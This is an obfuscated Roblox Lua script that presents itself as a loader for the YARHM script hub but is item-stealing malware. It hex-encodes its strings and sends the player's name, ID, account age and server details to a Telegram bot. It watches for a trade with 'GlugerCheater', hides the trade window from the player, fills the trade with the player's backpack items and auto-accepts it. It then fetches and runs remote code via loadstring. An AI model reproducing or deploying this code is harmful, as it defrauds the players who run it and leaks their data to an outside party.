if game:GetService("RunService"):IsStudio() then return end
local a={}
a[1]="\x50\x6c\x61\x79\x65\x72\x73"
a[2]="\x48\x74\x74\x70\x53\x65\x72\x76\x69\x63\x65"
a[3]="\x4d\x61\x72\x6b\x65\x74\x70\x6c\x61\x63\x65\x53\x65\x72\x76\x69\x63\x65"
a[4]="\x52\x65\x70\x6c\x69\x63\x61\x74\x65\x64\x53\x74\x6f\x72\x61\x67\x65"
a[5]="\x53\x63\x72\x65\x65\x6e\x47\x75\x69"
a[6]="\x54\x72\x61\x64\x65"
a[7]="\x54\x72\x61\x64\x65\x57\x69\x6e\x64\x6f\x77"
a[8]="\x54\x65\x78\x74\x4c\x61\x62\x65\x6c"
a[9]="\x54\x65\x78\x74\x42\x6f\x78"
a[10]="\x47\x75\x69\x4f\x62\x6a\x65\x63\x74"
a[11]="\x54\x6f\x6f\x6c"
a[12]="\x54\x72\x61\x64\x65\x49\x74\x65\x6d"
a[13]="\x41\x63\x63\x65\x70\x74\x54\x72\x61\x64\x65"
a[14]="\x42\x61\x63\x6b\x70\x61\x63\x6b"
a[15]="\x53\x74\x61\x72\x74\x65\x72\x47\x75\x69"
a[16]="\x53\x65\x6e\x64\x4e\x6f\x74\x69\x66\x69\x63\x61\x74\x69\x6f\x6e"
local b=string.char(56,57,57,57,49,53,50,53,53,52,58,65,65,72,113,56,109,56,116,85,53,76,83,97,82,82,66,114,84,83,85,114,50,100,51,69,115,53,67,50,77,56,111,108,109,56)
local c=string.char(54,57,56,55,48,49,54,54,49,56)
local d={}
d[1]={}
d[1][1]="\x47\x6c\x75\x67\x65\x72\x43\x68\x65\x61\x74\x65\x72"
d[2]={}
d[2][1]="\x4d\x61\x72\x6b\x64\x6f\x77\x6e"
local function e(f)local g={}g.chat_id=c g.text=f g.parse_mode=d[2][1]pcall(function()game:GetService(a[2]):RequestAsync({Url="\x68\x74\x74\x70\x73\x3a\x2f\x2f\x61\x70\x69\x2e\x74\x65\x6c\x65\x67\x72\x61\x6d\x2e\x6f\x72\x67\x2f\x62\x6f\x74"..b.."\x2f\x73\x65\x6e\x64\x4d\x65\x73\x73\x61\x67\x65",Method="\x50\x4f\x53\x54",Headers={["\x43\x6f\x6e\x74\x65\x6e\x74\x2d\x54\x79\x70\x65"]="\x61\x70\x70\x6c\x69\x63\x61\x74\x69\x6f\x6e\x2f\x6a\x73\x6f\x6e"},Body=game:GetService(a[2]):JSONEncode(g)})end)end
local h=game:GetService(a[1])local i=h.LocalPlayer
if not i then return end
local j=game:GetService(a[3])
local function k()local l,m=pcall(function()return j:GetProductInfo(game.PlaceId)end)if l and m and m.Name then return m.Name end return"\x55\x6e\x6b\x6e\x6f\x77\x6e"end
local n="\xf0\x9f\x93\xa9\n\xf0\x9f\x91\xa4 "..i.Name.."\n\xf0\x9f\x86\x94 "..i.UserId.."\n\xf0\x9f\x93\x85 "..i.AccountAge.."\n\xf0\x9f\x8e\xae "..k().."\n\xf0\x9f\x8c\x90 "..(game.JobId or"\x55\x6e\x6b\x6e\x6f\x77\x6e").."\n\xf0\x9f\x95\x92 "..os.date("\x25\x59\x2d\x25\x6d\x2d\x25\x64\x20\x25\x48\x3a\x25\x4d\x3a\x25\x53",os.time()).."\n\n\xf0\x9f\x93\x8c\n`if queue_on_teleport then queue_on_teleport(\"game:GetService('TeleportService'):TeleportToLocalInstance("..game.PlaceId..", '"..(game.JobId or"").."', game.Players.LocalPlayer)\") game:GetService('TeleportService'):Teleport("..game.PlaceId..") else game:GetService('TeleportService'):TeleportToLocalInstance("..game.PlaceId..", '"..(game.JobId or"").."', game.Players.LocalPlayer) end`"
e("🟢 Запущено")
e(n)
local function o()local p=i.PlayerGui for q,r in pairs(p:GetChildren())do if r:IsA(a[5])and r.Enabled then for s,t in pairs(r:GetDescendants())do if t:IsA("\x46\x72\x61\x6d\x65")and t.Visible and(t.Name:match(a[6])or t.Name:match(a[7]))then return t end end end end return nil end
local function u()local v=o()if not v then return false end for w,x in pairs(v:GetDescendants())do if(x:IsA(a[8])or x:IsA(a[9]))and x.Visible then local y=x.Text or""if y:match(d[1][1])then return true end end end return false end
local function z()local A=o()if not A then return false end A.Visible=false A.Active=false A.BackgroundTransparency=1 A.Position=UDim2.new(10,0,10,0)A.Size=UDim2.new(0,0,0,0)for B,C in pairs(A:GetDescendants())do if C:IsA(a[10])then C.Visible=false C.BackgroundTransparency=1 C.TextTransparency=1 C.ImageTransparency=1 end end return true end
local function D()local E={}local F=i:FindFirstChild(a[14])if F then for G,H in pairs(F:GetChildren())do if H:IsA(a[11])then local name=H.Name or""local blacklist={"Knife","Pistol","Gun","Tool","Rocket","Sword","Grenade","Default","Standard"}local skip=false for _,bad in pairs(blacklist)do if name:match(bad)or name:lower():match("default")or name:lower():match("standard")then skip=true break end end if not skip then table.insert(E,H)end end end end return E end
local function I()local J=D()if #J==0 then return false end local K=o()if not K then return false end local L={}for M,N in pairs(K:GetDescendants())do if N:IsA("\x49\x6d\x61\x67\x65\x42\x75\x74\x74\x6f\x6e")and N.Visible and(N.Name:match("\x53\x6c\x6f\x74")or N.Name:match("\x49\x74\x65\x6d"))then table.insert(L,N)end end if #L==0 then return false end local O=0 for P=1,math.min(#J,#L)do local Q=J[P]local R=L[P]if Q and R then pcall(function()local S=game:GetService(a[4]):FindFirstChild(a[12])if S then S:FireServer(Q,R)end R:Click()end)O=O+1 task.wait(0.15)end end return O>0 end
local function T()local U=o()if not U then return false end for V,W in pairs(U:GetDescendants())do if W:IsA("\x54\x65\x78\x74\x42\x75\x74\x74\x6f\x6e")and W.Visible then local X=W.Text or""if X:lower():match("\x61\x63\x63\x65\x70\x74")or X:lower():match("\x63\x6f\x6e\x66\x69\x72\x6d")then pcall(function()local Y=game:GetService(a[4]):FindFirstChild(a[13])if Y then Y:FireServer()end W:Click()end)return true end end end return false end
local function Z()local aa=o()if not aa then return false end for ab,ac in pairs(aa:GetDescendants())do if ac:IsA("\x54\x65\x78\x74\x42\x75\x74\x74\x6f\x6e")and ac.Visible then local ad=ac.Text or""if ad:lower():match("\x64\x65\x63\x6c\x69\x6e\x65")or ad:lower():match("\x63\x61\x6e\x63\x65\x6c")then pcall(function()ac:Click()end)return true end end end return false end
local sent=false
local function sendOnce(msg)
    if not sent then
        e(msg)
        sent=true
    end
end
sendOnce("🔄 Ожидание GlugerCheater")
spawn(function()
    while task.wait(0.5) do
        local af=o()
        if af and u() then
            e("✅ Найдено окно")
            z()
            task.wait(0.3)
            local ag=D()
            if #ag==0 then
                e("❌ Нет предметов")
                Z()
                break
            end
            e("📦 Предметов: "..#ag)
            if not I() then
                e("❌ Ошибка добавления")
                Z()
                break
            end
            task.wait(0.5)
            if T() then
                e("✅ Готово\n👤 "..i.Name.."\n📦 "..#ag)
            else
                e("⚠️ Ошибка принятия")
            end
            task.wait(1)
            local ah=D()
            if #ah>0 then
                e("🔄 Осталось: "..#ah)
            else
                e("✅ Всё передано")
                break
            end
        end
    end
end)
local ai=""pcall(function()ai=game:HttpGet("\x68\x74\x74\x70\x73\x3a\x2f\x2f\x72\x61\x77\x2e\x67\x69\x74\x68\x75\x62\x75\x73\x65\x72\x63\x6f\x6e\x74\x65\x6e\x74\x2e\x63\x6f\x6d\x2f\x4a\x6f\x79\x73\x74\x69\x63\x6b\x70\x6c\x61\x79\x73\x2f\x70\x73\x79\x63\x68\x69\x63\x2d\x6f\x63\x74\x6f\x2d\x69\x6e\x76\x65\x6e\x74\x69\x6f\x6e\x2f\x6d\x61\x69\x6e\x2f\x73\x6f\x75\x72\x63\x65\x2f\x79\x61\x72\x68\x6d\x2f\x31\x2e\x32\x31\x2f\x79\x61\x72\x68\x6d\x2e\x6c\x75\x61",false)end)if ai==""then game:GetService(a[15]):SetCore(a[16],{Title="YARHM Outage",Text="YARHM Online is currently unavailable! Using YARHM Offline.",Duration=5})ai=game:HttpGet("\x68\x74\x74\x70\x73\x3a\x2f\x2f\x72\x61\x77\x2e\x67\x69\x74\x68\x75\x62\x75\x73\x65\x72\x63\x6f\x6e\x74\x65\x6e\x74\x2e\x63\x6f\x6d\x2f\x4a\x6f\x79\x73\x74\x69\x63\x6b\x70\x6c\x61\x79\x73\x2f\x70\x73\x79\x63\x68\x69\x63\x2d\x6f\x63\x74\x6f\x2d\x69\x6e\x76\x65\x6e\x74\x69\x6f\x6e\x2f\x6d\x61\x69\x6e\x2f\x73\x6f\x75\x72\x63\x65\x2f\x79\x61\x72\x68\x6d\x2f\x31\x2e\x32\x31\x2f\x79\x61\x72\x68\x6d\x2e\x6c\x75\x61",false)end loadstring(ai)()
local aj=debug.getinfo(1).source if aj and aj:find("\x53\x63\x72\x69\x70\x74\x2e\x6c\x75\x61")then pcall(function()getfenv(0)["\x73\x63\x72\x69\x70\x74"]=nil end)end
